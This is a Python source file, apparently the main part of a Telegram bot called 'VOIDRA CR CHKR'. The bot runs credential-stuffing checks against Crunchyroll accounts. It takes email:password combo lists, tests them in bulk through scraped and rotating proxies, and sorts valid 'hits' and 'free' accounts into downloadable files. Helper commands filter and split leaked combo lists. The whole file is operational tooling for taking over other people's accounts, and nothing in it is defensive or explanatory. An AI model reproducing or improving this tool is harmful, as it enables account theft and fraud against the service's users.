                            f"🔄 <b>Auto-requeue</b>: retrying {len(requeue)} combos...",
                            parse_mode=ParseMode.HTML)
                        for _ in range(2):
                            if stop_ev.is_set() or not await pool.all_dead():
                                break
                            await asyncio.sleep(5)
                    if stop_ev.is_set() or not requeue:
                        break
                    rq_copy = requeue[:]
                    requeue.clear()
                    await run_pass(rq_copy, 2)
    finally:
        stop_ev.set()
        updater_task.cancel()
        if topup_task is not None:
            topup_task.cancel()
        try:
            await updater_task
        except asyncio.CancelledError:
            pass
        if topup_task is not None:
            try:
                await topup_task
            except asyncio.CancelledError:
                pass
        user_tasks.pop(uid, None)
        user_bulk_active[uid] = False
        user_pending_detect.pop(uid, None)
        _speed_trackers.pop(uid, None)

    leftover = [f"{unique_combos[i][0]}:{unique_combos[i][1]}"
                for i in range(total) if i not in processed]
    if stop_ev.is_set() and leftover:
        left_name = f"leftover_{uid}_{int(time.time())}.txt"
        _write_temp_file(left_name, "\n".join(leftover))
        await _send_and_remove(ctx.bot, update.effective_chat.id, left_name,
                               filename=f"leftover_{len(leftover)}.txt",
                               caption=f"📦 Leftover: {len(leftover)}")

    final_msg = (
        f"{'⏹️ <b>Stopped</b>' if stop_ev.is_set() else '🚀 <b>Completed</b>'} — VOIDRA CR CHKR\n\n"
        f"✅ Hit: {len(hits)}\n"
        f"❎ Free: {len(frees)}\n"
        f"❌ Fail: {len(fails)}\n"
        f"🔴 PxyFail: {len(pfails)}\n"
        f"📦 Total: {checked}/{total}\n"
        f"🔄 Requeues: {tracker.requeues}"
    )
    await safe_edit_message_text(ctx.bot, update.effective_chat.id, sm.message_id,
                                 final_msg, parse_mode=ParseMode.HTML)

    ts = int(time.time())
    for name, data in [("HITS", hits), ("FREE", frees), ("FAILS", fails), ("PROXY_FAILS", pfails)]:
        if data:
            fname = f"{name}_{len(data)}_{ts}.txt"
            content = (f"VOIDRA CR CHKR {name}\n{'=' * 50}\nTotal: {len(data)}\n{'=' * 50}\n\n"
                       + "\n\n------------\n\n".join(data))
            await _send_and_remove(ctx.bot, update.effective_chat.id, fname,
                                   filename=f"{name}_{len(data)}.txt",
                                   caption=f"{name}: {len(data)}")


# ==================== COMMANDS ====================
@require_channel
async def start(update, ctx):
    uid = update.effective_user.id
    ensure_user_in_db(uid, update.effective_user.username or update.effective_user.first_name or str(uid))
    kb_rows = [
        [InlineKeyboardButton("🍣 Crunchyroll Checker", callback_data="checker_crunchyroll")],
        [InlineKeyboardButton("🛡️ Proxy", callback_data="proxy_menu"),
         InlineKeyboardButton("🛠️ Tools", callback_data="tools_menu")],
        [InlineKeyboardButton("👤 My Profile", callback_data="my_profile")],
        [InlineKeyboardButton("⚡ Speed Report", callback_data="speed_report")],
    ]
    if uid == OWNER_ID:
        kb_rows.append([InlineKeyboardButton("👑 Owner Panel", callback_data="owner_panel")])
    kb = InlineKeyboardMarkup(kb_rows)
    msg = ("🤖 <b>VOIDRA CR CHKR</b>\n\n"
           "🚀 V2 Async Engine — Faster, Smarter, Zero Missed Hits\n"
           "🕷️ Built-in Proxy Scraper\n\n"
           "Use the menu below to get started.")
    if update.callback_query:
        await update.callback_query.edit_message_text(msg, reply_markup=kb, parse_mode=ParseMode.HTML)
    else:
        await _reply(update, msg, reply_markup=kb)


async def owner_panel_callback(update, ctx):
    q = update.callback_query
    if q.from_user.id != OWNER_ID:
        await q.answer("Access denied.", show_alert=True)
        return
    await q.answer()
    text = (
        "<b>👑 Owner Panel</b>\n\n"
        "<b>Commands:</b>\n"
        "• /adminbotoff – Turn bot off\n"
        "• /adminboton – Turn bot on\n"
        "• /broadcast – Broadcast to all users\n"
        "• /setadminproxy – Set admin proxies\n"
        "• /deladminproxy – Remove admin proxies\n"
        "• /scrape – Scrape fresh CR-tested proxies\n"
        "• /stats – Show stats\n"
        "• /speed – Live throughput report\n"
        "• /split, /filter – Tools\n"
        "• /setproxy, /delproxy, /myproxy – Proxy management\n\n"
        f"Owner ID: <code>{OWNER_ID}</code>"
    )
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="back_to_main")]])
    await q.edit_message_text(text, reply_markup=kb, parse_mode=ParseMode.HTML)


async def my_profile_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    user = q.from_user
    data = load_user_from_db(user.id)
    extra = ""
    if data:
        extra = (f"\n\n📊 <b>Stats</b>\n"
                 f"Total: {data['total_checked']}\n"
                 f"✅ {data['total_hits']} ❎ {data['total_free']} "
                 f"❌ {data['total_fail']} 🔴 {data['total_proxy_fail']}")
    profile = (
        f"<b>👤 My Profile</b>\n\n"
        f"<b>Name:</b> {escape_html(user.full_name)}\n"
        f"<b>Username:</b> {'@' + escape_html(user.username) if user.username else 'N/A'}\n"
        f"<b>ID:</b> <code>{user.id}</code>{extra}"
    )
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="back_to_main")]])
    await q.edit_message_text(profile, reply_markup=kb, parse_mode=ParseMode.HTML)


async def tools_menu_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    msg = (
        "<b>🛠️ Tools</b>\n\n"
        "📋 <b>/filter</b> – extract unique email:pass from text/file\n"
        "✂️ <b>/split</b> – split any text/file into chunks\n"
        "🕷️ <b>/scrape</b> – scrape fresh CR-tested proxies\n\n"
        "Reply to a .txt file or message with the command."
    )
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="back_to_main")]])
    await q.edit_message_text(msg, reply_markup=kb, parse_mode=ParseMode.HTML)


async def checker_crunchyroll_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔍 /check (single)", callback_data="cr_cmd_check")],
        [InlineKeyboardButton("📝 /mcheck (mass)", callback_data="cr_cmd_mass")],
        [InlineKeyboardButton("📦 /bulk (from file)", callback_data="cr_cmd_bulk")],
        [InlineKeyboardButton("⏹️ Stop Checking", callback_data="cr_cmd_stop")],
        [InlineKeyboardButton("🔙 Back", callback_data="back_to_main")]
    ])
    await q.edit_message_text(
        "<b>🍣 VOIDRA CR CHKR — V2</b>\n\n"
        "• <code>/check email:pass</code> or reply\n"
        "• <code>/mcheck ...</code> max 15 combos inline\n"
        "• Reply to a .txt file with <code>/bulk</code> (up to 100,000 lines)\n"
        "• Or simply <b>send a .txt file / paste combos</b> – auto-detected.\n\n"
        "⚡ V2: async engine + auto-requeue (zero missed hits)\n"
        "🕷️ Built-in proxy scraper (auto-refills when all dead)\n"
        "Use /setproxy or /scrape first!",
        reply_markup=kb, parse_mode=ParseMode.HTML)


async def proxy_menu_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    personal = user_proxies.get(uid, [])
    admin = get_admin_proxies()
    msg = "🛡️ <b>Proxy Settings</b>\n\n"
    msg += f"Your proxies: {len(personal)}\n"
    if admin:
        msg += "Admin proxy active (hidden)\n"
    pool = _proxy_pools.get(uid)
    if pool:
        snap = await pool.snapshot()
        msg += (f"\n💚 <b>Live Health</b>\n"
                f"Alive: {snap['alive']} | Dead: {snap['dead']}\n"
                f"Healthy: {snap['healthy']} | Recovering: {snap['recovering']}")
    msg += "\n\nCommands: /setproxy, /delproxy, /myproxy, /scrape"
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🕷️ Scrape CR Proxies", callback_data="scrape_start")],
        [InlineKeyboardButton("🧪 Test Proxy", callback_data="test_proxy")],
        [InlineKeyboardButton("🔙 Back", callback_data="back_to_main")]
    ])
    await q.edit_message_text(msg, reply_markup=kb, parse_mode=ParseMode.HTML)


async def scrape_start_callback(update, ctx):
    q = update.callback_query
    await q.answer("🕷️ Starting scrape...")
    uid = q.from_user.id
    await _run_scrape_with_ui(ctx, q.message.chat_id, q.message.message_id, uid)


async def _run_scrape_with_ui(ctx, chat_id, message_id, uid):
    global _scrape_task, _scrape_status
    if _scrape_task and not _scrape_task.done():
        await safe_edit_message_text(ctx.bot, chat_id, message_id,
                                     "⚠️ Scrape already running. Wait...",
                                     parse_mode=ParseMode.HTML)
        return

    async def do_scrape():
        try:
            working = await scrape_and_test_proxies(REFILL_TEST_COUNT)
            existing = user_proxies.get(uid, [])
            all_p = list(dict.fromkeys(existing + working))
            user_proxies[uid] = all_p
            save_user_proxies(uid, all_p)
            pool = _proxy_pools.pop(uid, None)
            if pool:
                await pool.stop_reaper()
            await safe_edit_message_text(ctx.bot, chat_id, message_id,
                f"✅ <b>Scrape Complete</b>\n\n"
                f"🕷️ Found: <b>{len(working)}</b> working proxies\n"
                f"📦 Total in your list: <b>{len(all_p)}</b>\n\n"
                f"Use /setproxy to add manually or /myproxy to view.",
                parse_mode=ParseMode.HTML)
        except Exception as e:
            await safe_edit_message_text(ctx.bot, chat_id, message_id,
                f"❌ Scrape failed: {escape_html(str(e))}", parse_mode=ParseMode.HTML)

    _scrape_task = asyncio.create_task(do_scrape())
    await _scrape_task


async def _test_and_purge_personal_proxies(uid, ctx, message):
    personal = user_proxies.get(uid, [])
    if not personal:
        return "❌ No personal proxies to test."
    working, failed = [], []
    total = len(personal)
    sem = asyncio.Semaphore(PROXY_TEST_CONCURRENCY)
    tested = 0
    lock = asyncio.Lock()

    async def test_one(proxy_url):
        nonlocal tested
        async with sem:
            ok = await test_proxy_health(proxy_url)
            async with lock:
                tested += 1
                if ok:
                    working.append(proxy_url)
                else:
                    failed.append(proxy_url)

    tasks = [asyncio.create_task(test_one(p)) for p in personal]
    await asyncio.gather(*tasks)

    user_proxies[uid] = working
    save_user_proxies(uid, working)
    pool = _proxy_pools.pop(uid, None)
    if pool:
        await pool.stop_reaper()

    result = "🧪 <b>Proxy Test Results</b>\n\n"
    result += f"✅ Working: {len(working)}\n"
    if failed:
        result += f"❌ Removed: {len(failed)}\n"
    if not working:
        result += "\n⚠️ No working proxies left."
    return result


async def test_proxy_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    personal = user_proxies.get(uid, [])
    admin = get_admin_proxies()
    if personal:
        await q.edit_message_text("🧪 Starting proxy test...")
        result = await _test_and_purge_personal_proxies(uid, ctx, q.message)
        await q.edit_message_text(result, parse_mode=ParseMode.HTML)
    elif admin:
        proxy_url = admin[0]
        await q.edit_message_text("🧪 Testing admin proxy...")
        ok = await test_proxy_health(proxy_url)
        if not ok:
            await q.edit_message_text("❌ Admin proxy test failed.")
            return
        exit_ip = await fetch_exit_ip(proxy_url)
        if exit_ip:
            await q.edit_message_text(
                f"✅ Admin proxy working!\n🌍 Exit IP: <code>{escape_html(exit_ip)}</code>",
                parse_mode=ParseMode.HTML)
        else:
            await q.edit_message_text("✅ Admin proxy working!")
    else:
        await q.edit_message_text("❌ No proxy to test.")


@require_channel
async def myproxy_cmd(update, ctx):
    uid = update.effective_user.id
    personal = user_proxies.get(uid, [])
    admin = get_admin_proxies()
    if not personal and not admin:
        await _reply(update, "No proxy set. Use /scrape or /setproxy.")
        return
    msg = "🛡️ <b>Your Proxies</b>\n\n"
    if personal:
        msg += "<b>Personal:</b>\n"
        msg += "\n".join(f"• <code>{escape_html(mask_proxy(p))}</code>" for p in personal[:10])
        if len(personal) > 10:
            msg += f"\n... and {len(personal) - 10} more"
    if admin:
        if personal:
            msg += "\n\n"
        msg += "<b>Admin proxy active</b> (shared)"
    await _reply(update, msg)


@require_channel
async def setproxy_cmd(update, ctx):
    uid = update.effective_user.id
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text:
        await _reply(update, "Usage: /setproxy ip:port:user:pass (or paste list, or reply to .txt)")
        return
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    proxies = []
    for l in lines:
        p = parse_proxy_input(l)
        if p:
            proxies.append(p)
    if not proxies:
        await _reply(update, "❌ No valid proxies found.")
        return
    existing = user_proxies.get(uid, [])
    all_p = list(dict.fromkeys(existing + proxies))
    user_proxies[uid] = all_p
    save_user_proxies(uid, all_p)
    pool = _proxy_pools.pop(uid, None)
    if pool:
        await pool.stop_reaper()
    await _reply(update, f"✅ Added {len(proxies)} proxies. Total: {len(all_p)}")


@require_channel
async def delproxy_cmd(update, ctx):
    uid = update.effective_user.id
    args = ctx.args or []
    if not args or args[0].lower() == "all":
        user_proxies[uid] = []
        save_user_proxies(uid, [])
        pool = _proxy_pools.pop(uid, None)
        if pool:
            await pool.stop_reaper()
        await _reply(update, "🗑️ All your proxies removed.")
        return
    target = parse_proxy_input(' '.join(args))
    existing = user_proxies.get(uid, [])
    if target and target in existing:
        existing.remove(target)
        user_proxies[uid] = existing
        save_user_proxies(uid, existing)
        await _reply(update, "✅ Proxy removed.")
    else:
        await _reply(update, "❌ Proxy not found.")


@require_channel
async def scrape_cmd(update, ctx):
    uid = update.effective_user.id
    msg = await _reply(update, "🕷️ <b>Scraping fresh proxies</b>...\nTesting against Crunchyroll...")
    await _run_scrape_with_ui(ctx, msg.chat_id, msg.message_id, uid)


@require_channel
async def check_cmd(update, ctx):
    uid = update.effective_user.id
    if is_user_check_busy(uid):
        await _reply(update, "⚠️ Already running. Use /stop.")
        return
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text:
        await _reply(update, "Usage: /check email:pass or reply to a combo")
        return
    combos = extract_combos(text)
    if not combos:
        await _reply(update, "No email:pass found.")
        return
    u, p = combos[0]
    proxies = get_effective_proxies(uid)
    wait = await safe_reply_text(update.effective_message, "⏳ Please wait…", parse_mode=ParseMode.HTML)
    pool = await get_proxy_pool(uid) if proxies else None

    async def run():
        client = CrunchyrollClient(u, p, pool, max_retries=get_max_retries(uid))
        user_tasks[uid] = {'event': None, 'checkers': [client]}
        user_bulk_active[uid] = True
        try:
            rt, details, report = await client.check_account()
            if rt == 'HIT':
                update_user_stats(uid, hit=1)
            elif rt == 'FREE':
                update_user_stats(uid, free=1)
            elif rt == 'PROXY_FAIL':
                update_user_stats(uid, proxy_fail=1)
            else:
                update_user_stats(uid, fail=1)
            await safe_edit_message_text(ctx.bot, wait.chat_id, wait.message_id, report, parse_mode=ParseMode.HTML)
        except Exception as e:
            await safe_edit_message_text(ctx.bot, wait.chat_id, wait.message_id,
                                         f"❌ {escape_html(str(e))}", parse_mode=ParseMode.HTML)
        finally:
            user_tasks.pop(uid, None)
            user_bulk_active[uid] = False
            user_pending_detect.pop(uid, None)
    asyncio.create_task(run())


@require_channel
async def bulk_cmd(update, ctx):
    uid = update.effective_user.id
    if is_user_check_busy(uid):
        await _reply(update, "⚠️ Already running. Use /stop.")
        return
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await _reply(update, "Reply to a .txt file with /bulk")
        return
    doc = update.message.reply_to_message.document
    if not doc.file_name.lower().endswith('.txt'):
        await _reply(update, "Only .txt files are supported.")
        return
    wait_msg = await safe_reply_text(update.effective_message, "⏳ Please wait…", parse_mode=ParseMode.HTML)
    try:
        content = await download_file_with_retries(ctx, doc.file_id, timeout=600)
    except Exception:
        await safe_edit_message_text(ctx.bot, wait_msg.chat_id, wait_msg.message_id,
                                     "❌ Download error.", parse_mode=ParseMode.HTML)
        return
    combos = extract_combos(content)
    unique = list(dict.fromkeys(combos))
    if uid not in admin_ids and len(unique) > MAX_BULK_LINES:
        await safe_edit_message_text(ctx.bot, wait_msg.chat_id, wait_msg.message_id,
                                     f"⚠️ File has {len(unique)} combos, max {MAX_BULK_LINES}.")
        return
    if not unique:
        await safe_edit_message_text(ctx.bot, wait_msg.chat_id, wait_msg.message_id, "No valid combos found.")
        return
    await safe_edit_message_text(ctx.bot, wait_msg.chat_id, wait_msg.message_id,
                                 f"♻️ Removed {len(combos) - len(unique)} duplicates.\nStarting check...")
    await safe_delete_message(ctx.bot, wait_msg.chat_id, wait_msg.message_id)
    task = asyncio.create_task(run_combos_check(update, ctx, unique, uid))
    running_tasks[uid] = task
    try:
        await task
    except Exception as e:
        logger.error(f"bulk check failed: {e}")
    finally:
        running_tasks.pop(uid, None)


@require_channel
async def mcheck_cmd(update, ctx):
    uid = update.effective_user.id
    if is_user_check_busy(uid):
        await _reply(update, "⚠️ Already running. Use /stop.")
        return
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text:
        await _reply(update, f"/mcheck email:pass or reply, max {MAX_MASS_CHECK}")
        return
    combos = extract_combos(text)
    if not combos:
        await _reply(update, "No combos.")
        return
    if len(combos) > MAX_MASS_CHECK:
        await _reply(update, f"Max {MAX_MASS_CHECK} combos.")
        return
    unique = list(dict.fromkeys(combos))
    await _reply(update, f"Starting mass check of {len(unique)} combos...")
    task = asyncio.create_task(run_combos_check(update, ctx, unique, uid))
    running_tasks[uid] = task
    try:
        await task
    except Exception as e:
        logger.error(f"mass check failed: {e}")
    finally:
        running_tasks.pop(uid, None)


@require_channel
async def stop_cmd(update, ctx):
    uid = update.effective_user.id
    if not user_bulk_active.get(uid):
        await _reply(update, "ℹ️ No active check.")
        return
    task_info = user_tasks.get(uid)
    if task_info:
        ev = task_info.get('event')
        if ev:
            ev.set()
    task = running_tasks.get(uid)
    if task and not task.done():
        task.cancel()
    await _reply(update, "⏹️ Stop requested.")


@require_channel
async def speed_cmd(update, ctx):
    uid = update.effective_user.id
    tracker = _speed_trackers.get(uid)
    if tracker:
        await _reply(update, tracker.summary())
    else:
        await _reply(update, "⚡ No active check running.")


@require_channel
async def filter_cmd(update, ctx):
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text and update.message.reply_to_message and update.message.reply_to_message.document:
        try:
            text = await download_file_with_retries(ctx, update.message.reply_to_message.document.file_id)
        except Exception:
            await _reply(update, "❌ Download failed.")
            return
    if not text:
        await _reply(update, "Usage: /filter or reply to a .txt file")
        return
    combos = extract_combos(text)
    unique = list(dict.fromkeys(combos))
    if not unique:
        await _reply(update, "No combos found.")
        return
    content = "\n".join(f"{e}:{p}" for e, p in unique)
    fname = f"filtered_{len(unique)}.txt"
    _write_temp_file(fname, content)
    await _send_and_remove(ctx.bot, update.effective_chat.id, fname,
                           filename=fname, caption=f"📋 Unique combos: {len(unique)}")


@require_channel
async def split_cmd(update, ctx):
    args = ctx.args or []
    if not args or not args[0].isdigit():
        await _reply(update, "Usage: /split <chunk_size> (reply to .txt or paste text)")
        return
    size = int(args[0])
    if size < 1 or size > 100000:
        await _reply(update, "Size must be 1-100000.")
        return
    text = (update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text and update.message.reply_to_message and update.message.reply_to_message.document:
        try:
            text = await download_file_with_retries(ctx, update.message.reply_to_message.document.file_id)
        except Exception:
            await _reply(update, "❌ Download failed.")
            return
    if not text:
        await _reply(update, "Reply to a .txt file or paste text.")
        return
    lines = [l for l in text.splitlines() if l.strip()]
    if not lines:
        await _reply(update, "No lines.")
        return
    chunks = [lines[i:i + size] for i in range(0, len(lines), size)]
    for idx, chunk in enumerate(chunks, 1):
        fname = f"chunk_{idx}_of_{len(chunks)}.txt"
        _write_temp_file(fname, "\n".join(chunk))
        await _send_and_remove(ctx.bot, update.effective_chat.id, fname,
                               filename=fname, caption=f"Chunk {idx}/{len(chunks)} ({len(chunk)} lines)")


@require_channel
async def stats_cmd(update, ctx):
    uid = update.effective_user.id
    data = load_user_from_db(uid)
    if not data:
        await _reply(update, "No stats yet.")
        return
    msg = (
        f"📊 <b>Your Stats</b>\n\n"
        f"Total: <b>{data['total_checked']}</b>\n"
        f"✅ Hits: {data['total_hits']}\n"
        f"❎ Free: {data['total_free']}\n"
        f"❌ Fail: {data['total_fail']}\n"
        f"🔴 Proxy Fail: {data['total_proxy_fail']}"
    )
    await _reply(update, msg)


async def adminbotoff_cmd(update, ctx):
    if update.effective_user.id != OWNER_ID:
        return
    set_admin_config('bot_enabled', 'false')
    global BOT_ENABLED
    BOT_ENABLED = False
    await _reply(update, "⛔ Bot disabled.")


async def adminboton_cmd(update, ctx):
    if update.effective_user.id != OWNER_ID:
        return
    set_admin_config('bot_enabled', 'true')
    global BOT_ENABLED
    BOT_ENABLED = True
    await _reply(update, "✅ Bot enabled.")


async def broadcast_cmd(update, ctx):
    if update.effective_user.id != OWNER_ID:
        return
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text:
        await _reply(update, "Usage: /broadcast <text> or reply to a message")
        return
    user_ids = get_all_user_ids()
    sent = failed = 0
    status = await _reply(update, f"📢 Broadcasting to {len(user_ids)} users...")
    for uid in user_ids:
        try:
            await safe_send_message(ctx.bot, uid, text)
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)
    await safe_edit_message_text(ctx.bot, status.chat_id, status.message_id,
                                 f"✅ Broadcast done.\nSent: {sent}\nFailed: {failed}")


async def setadminproxy_cmd(update, ctx):
    if update.effective_user.id != OWNER_ID:
        return
    text = ' '.join(ctx.args) if ctx.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None)
    if not text:
        await _reply(update, "Usage: /setadminproxy <proxies> or reply to .txt")
        return
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    proxies = [p for l in lines if (p := parse_proxy_input(l))]
    if not proxies:
        await _reply(update, "❌ No valid proxies.")
        return
    existing = get_admin_proxies()
    all_p = list(dict.fromkeys(existing + proxies))
    set_admin_proxies(all_p)
    await _reply(update, f"✅ Admin proxies set. Total: {len(all_p)}")


async def deladminproxy_cmd(update, ctx):
    if update.effective_user.id != OWNER_ID:
        return
    set_admin_proxies([])
    await _reply(update, "🗑️ Admin proxies cleared.")


async def back_to_main_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    await start(update, ctx)


async def cr_cmd_check_callback(update, ctx):
    q = update.callback_query
    await q.answer("Use /check email:pass", show_alert=True)


async def cr_cmd_mass_callback(update, ctx):
    q = update.callback_query
    await q.answer("Use /mcheck email:pass ...", show_alert=True)


async def cr_cmd_bulk_callback(update, ctx):
    q = update.callback_query
    await q.answer("Reply to a .txt file with /bulk", show_alert=True)


async def cr_cmd_stop_callback(update, ctx):
    q = update.callback_query
    await q.answer("Use /stop", show_alert=True)


async def speed_report_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    tracker = _speed_trackers.get(uid)
    if tracker:
        await q.edit_message_text(tracker.summary(), parse_mode=ParseMode.HTML)
    else:
        await q.edit_message_text("⚡ No active check running.\n\nUse /speed during a bulk check for live stats.")


# ==================== AUTO-DETECT ====================
async def auto_detect_combos(update, ctx):
    if not BOT_ENABLED:
        if update.message:
            await safe_send_message(ctx.bot, update.effective_chat.id,
                                    "🛠 Bot is currently under maintenance.")
        return
    if update.message and update.message.text and update.message.text.startswith('/'):
        return
    uid = update.effective_user.id
    if user_bulk_active.get(uid):
        await safe_reply_text(update.message, "⚠️ You already have an active check. Use /stop first.")
        return
    user_pending_detect[uid] = time.time()

    combos = []
    download_error = False
    raw_text = None
    if update.message.document and update.message.document.file_name.lower().endswith('.txt'):
        try:
            content = await download_file_with_retries(ctx, update.message.document.file_id, timeout=600)
            raw_text = content
            combos = extract_combos(content)
        except Exception as e:
            logger.error(f"Download error: {e}")
            download_error = True
    elif update.message.text:
        raw_text = update.message.text
        combos = extract_combos(update.message.text)
    else:
        download_error = True

    plines = [l.strip() for l in raw_text.split('\n') if l.strip()] if raw_text else []
    pproxies = []
    for l in plines:
        pu = parse_proxy_input(l)
        if pu:
            pproxies.append(pu)

    async def _proxy_offer():
        callback_id = str(uuid.uuid4())
        pending_pasted_proxies[callback_id] = (pproxies, uid)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"🛡️ Add {len(pproxies)} proxies",
                                  callback_data=f"addpasted_{callback_id}")]
        ])
        await safe_reply_text(update.message,
            f"🛡️ <b>Proxy List Detected</b>\n\n"
            f"🔍 Found: <b>{len(pproxies)}</b> proxy lines\n\n"
            "Click below to test them live and add them.",
            reply_markup=kb, parse_mode=ParseMode.HTML)

    if plines and len(pproxies) == len(plines):
        user_pending_detect.pop(uid, None)
        await _proxy_offer()
        return

    if download_error or not combos:
        user_pending_detect.pop(uid, None)
        if download_error:
            await safe_reply_text(update.message, "❌ Download error.")
            return
        if pproxies and len(pproxies) * 2 >= len(plines):
            await _proxy_offer()
        return

    unique = list(dict.fromkeys(combos))
    if uid not in admin_ids and len(unique) > MAX_BULK_LINES:
        user_pending_detect.pop(uid, None)
        await safe_reply_text(update.message,
            f"⚠️ File has {len(unique)} combos, max {MAX_BULK_LINES}. Use /split.")
        return

    callback_id = str(uuid.uuid4())
    pending_bulk[callback_id] = (unique, uid)
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"✅ Check {len(unique)} combos", callback_data=f"auto_bulk_{callback_id}")]
    ])
    await safe_reply_text(update.message,
        f"📁 <b>Combo File Detected</b>\n\n"
        f"🔍 Found: <b>{len(unique)}</b> lines\n\n"
        "Click to start checking.",
        reply_markup=kb, parse_mode=ParseMode.HTML)


async def auto_bulk_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    parts = q.data.split("_", 2)
    if len(parts) < 3:
        await q.edit_message_text("❌ Invalid request.")
        return
    _, _, callback_id = parts
    data = pending_bulk.pop(callback_id, None)
    if not data:
        await q.edit_message_text("❌ Session expired.")
        return
    combos, user_id = data
    uid = q.from_user.id
    if uid != user_id:
        await q.answer("Not for you.", show_alert=True)
        return
    user_pending_detect.pop(uid, None)
    if user_bulk_active.get(uid):
        await q.edit_message_text("⚠️ Active check already running.")
        return
    await q.edit_message_text("⏳ Starting...", parse_mode=ParseMode.HTML)
    await safe_delete_message(ctx.bot, update.effective_chat.id, q.message.message_id)
    task = asyncio.create_task(run_combos_check(update, ctx, combos, uid))
    running_tasks[uid] = task
    try:
        await task
    except Exception as e:
        logger.error(f"auto bulk failed: {e}")
    finally:
        running_tasks.pop(uid, None)


async def addpasted_callback(update, ctx):
    q = update.callback_query
    await q.answer()
    parts = q.data.split("_", 2)
    if len(parts) < 3:
        return
    callback_id = parts[1] + "_" + parts[2] if len(parts) == 3 else parts[-1]
    data = pending_pasted_proxies.pop(callback_id, None)
    if not data:
        await q.edit_message_text("❌ Session expired.")
        return
    proxies, user_id = data
    uid = q.from_user.id
    if uid != user_id:
        await q.answer("Not for you.", show_alert=True)
        return
    await q.edit_message_text(f"🧪 Testing {len(proxies)} proxies...")
    sem = asyncio.Semaphore(PROXY_TEST_CONCURRENCY)
    working = []

    async def test_one(p):
        async with sem:
            if await test_proxy_health(p):
                working.append(p)

    await asyncio.gather(*[asyncio.create_task(test_one(p)) for p in proxies])
    existing = user_proxies.get(uid, [])
    all_p = list(dict.fromkeys(existing + working))
    user_proxies[uid] = all_p
    save_user_proxies(uid, all_p)
    pool = _proxy_pools.pop(uid, None)
    if pool:
        await pool.stop_reaper()
    await q.edit_message_text(
        f"✅ Added <b>{len(working)}</b> working proxies.\nTotal: {len(all_p)}",
        parse_mode=ParseMode.HTML)


# ==================== MAIN ====================
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("myproxy", myproxy_cmd))
    app.add_handler(CommandHandler("setproxy", setproxy_cmd))
    app.add_handler(CommandHandler("delproxy", delproxy_cmd))
    app.add_handler(CommandHandler("scrape", scrape_cmd))
    app.add_handler(CommandHandler("check", check_cmd))
    app.add_handler(CommandHandler("mcheck", mcheck_cmd))
    app.add_handler(CommandHandler("bulk", bulk_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("speed", speed_cmd))
    app.add_handler(CommandHandler("filter", filter_cmd))
    app.add_handler(CommandHandler("split", split_cmd))
    app.add_handler(CommandHandler("stats", stats_cmd))
    app.add_handler(CommandHandler("adminbotoff", adminbotoff_cmd))
    app.add_handler(CommandHandler("adminboton", adminboton_cmd))
    app.add_handler(CommandHandler("broadcast", broadcast_cmd))
    app.add_handler(CommandHandler("setadminproxy", setadminproxy_cmd))
    app.add_handler(CommandHandler("deladminproxy", deladminproxy_cmd))

    app.add_handler(CallbackQueryHandler(back_to_main_callback, pattern="^back_to_main$"))
    app.add_handler(CallbackQueryHandler(owner_panel_callback, pattern="^owner_panel$"))
    app.add_handler(CallbackQueryHandler(my_profile_callback, pattern="^my_profile$"))
    app.add_handler(CallbackQueryHandler(tools_menu_callback, pattern="^tools_menu$"))
    app.add_handler(CallbackQueryHandler(checker_crunchyroll_callback, pattern="^checker_crunchyroll$"))
    app.add_handler(CallbackQueryHandler(proxy_menu_callback, pattern="^proxy_menu$"))
    app.add_handler(CallbackQueryHandler(scrape_start_callback, pattern="^scrape_start$"))
    app.add_handler(CallbackQueryHandler(test_proxy_callback, pattern="^test_proxy$"))
    app.add_handler(CallbackQueryHandler(speed_report_callback, pattern="^speed_report$"))
    app.add_handler(CallbackQueryHandler(cr_cmd_check_callback, pattern="^cr_cmd_check$"))
    app.add_handler(CallbackQueryHandler(cr_cmd_mass_callback, pattern="^cr_cmd_mass$"))
    app.add_handler(CallbackQueryHandler(cr_cmd_bulk_callback, pattern="^cr_cmd_bulk$"))
    app.add_handler(CallbackQueryHandler(cr_cmd_stop_callback, pattern="^cr_cmd_stop$"))
    app.add_handler(CallbackQueryHandler(auto_bulk_callback, pattern="^auto_bulk_"))
    app.add_handler(CallbackQueryHandler(addpasted_callback, pattern="^addpasted_"))

    app.add_handler(MessageHandler(
        (filters.Document.TXT | filters.TEXT) & ~filters.COMMAND,
        auto_detect_combos
    ))
    app.add_error_handler(error_handler)

    logger.info("VOIDRA CR CHKR starting...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
